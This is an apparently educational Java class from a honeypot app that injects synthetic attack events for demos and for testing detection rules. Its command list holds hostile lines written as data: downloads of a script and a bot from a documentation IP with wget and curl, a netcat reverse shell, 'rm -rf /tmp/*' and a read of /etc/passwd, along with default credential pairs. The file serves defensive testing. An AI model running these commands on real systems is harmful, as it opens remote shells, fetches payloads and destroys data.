package com.thunderlock.pockethoneypot;

import java.util.Random;

/**
 * =============================================================================
 * ATTACKSIMULATOR.JAVA - Synthetic Threat Injection Engine for Demos & Testing
 * =============================================================================
 *
 * CONCEPT:
 * In a classroom, lab, or exam setting, you may not always have a second laptop
 * or network terminal available to send live attacks.
 * AttackSimulator solves this by generating realistic synthetic cyber attacks
 * directly on the device with the tap of a button!
 *
 * CRITICAL SAFETY ASSURANCE:
 * Uses ONLY official RFC 5737 documentation IP ranges:
 * - 192.0.2.0/24 (TEST-NET-1)
 * - 198.51.100.0/24 (TEST-NET-2)
 * - 203.0.113.0/24 (TEST-NET-3)
 * These IP addresses are globally reserved by IANA and CANNOT route across the internet.
 *
 * OOP CONCEPTS DEMONSTRATED:
 * 1. Encapsulation: Static utility class encapsulating test datasets and algorithms.
 * 2. Background Threading: 'simulateBurst()' spawns a new Thread to introduce 300ms
 *    delays between attempts, preventing UI lockups while testing the BruteForceRule.
 */
public class AttackSimulator {

    // RFC 5737 documentation IP blocks - guaranteed safe, non-routable on the internet
    private static final String[] FAKE_IPS = {
            "192.0.2.10", "192.0.2.45", "192.0.2.78", "192.0.2.200",
            "198.51.100.5", "198.51.100.33", "198.51.100.99", "198.51.100.150",
            "203.0.113.12", "203.0.113.55", "203.0.113.88", "203.0.113.201"
    };

    // Realistic attacker usernames from actual internet threat intelligence
    private static final String[] USERNAMES = {
            "root", "admin", "user", "test", "ubuntu", "pi", "oracle", "postgres"
    };

    // Realistic attacker passwords
    private static final String[] PASSWORDS = {
            "123456", "password", "admin", "root", "toor", "qwerty", "letmein", "default"
    };

    // Pool of both benign reconnaissance and dangerous exploit payloads
    private static final String[] COMMANDS = {
            "ls -la",                              // Harmless: list files (LOW)
            "uname -a",                            // Harmless: system info (LOW)
            "cat /etc/passwd",                     // Suspicious: read user accounts (LOW/MEDIUM)
            "whoami",                              // Harmless: check current user (LOW)
            "id",                                  // Harmless: user ID (LOW)
            "wget http://203.0.113.9/x.sh",        // CRITICAL: malware download via wget
            "chmod +x x.sh",                       // CRITICAL: execute permission via chmod
            "curl http://203.0.113.9/bot",         // CRITICAL: bot download via curl
            "rm -rf /tmp/*",                       // CRITICAL: wipe directory via rm -rf
            "nc -e /bin/sh 203.0.113.9 4444",      // CRITICAL: reverse shell backdoor via nc -e
            "bash -i",                             // CRITICAL: interactive shell
            "cd /tmp"                              // Harmless: change directory (LOW)
    };

    private static final Random random = new Random();

    /**
     * Simulates a single random attack event and injects it into AttackStore.
     */
    public static void simulateOne() {
        String ip = FAKE_IPS[random.nextInt(FAKE_IPS.length)];
        String user = USERNAMES[random.nextInt(USERNAMES.length)];
        String pass = PASSWORDS[random.nextInt(PASSWORDS.length)];
        String cmd = COMMANDS[random.nextInt(COMMANDS.length)];

        // Build synthetic event tagged "SIMULATED"
        AttackEvent event = new AttackEvent(ip, user, pass, cmd, "SIMULATED");
        AttackStore.getInstance().addEvent(event);
    }

    /**
     * Simulates a brute-force wave:
     * Fires 6 sequential events from the SAME IP address with a 300ms pause
     * between each. The 5th and 6th events trigger BruteForceRule (HIGH).
     *
     * Spawns a background Thread so Thread.sleep() does not freeze the UI!
     */
    public static void simulateBurst() {
        new Thread(() -> {
            // Pick ONE random IP to reuse across all 6 attempts
            String ip = FAKE_IPS[random.nextInt(FAKE_IPS.length)];

            for (int i = 0; i < 6; i++) {
                String user = USERNAMES[random.nextInt(USERNAMES.length)];
                String pass = PASSWORDS[random.nextInt(PASSWORDS.length)];
                String cmd = COMMANDS[random.nextInt(COMMANDS.length)];

                AttackEvent event = new AttackEvent(ip, user, pass, cmd, "SIMULATED");
                AttackStore.getInstance().addEvent(event);

                try {
                    // Delay 300ms between attempts to simulate rapid script firing
                    Thread.sleep(300);
                } catch (InterruptedException ignored) {
                    break;
                }
            }
        }).start();
    }
}
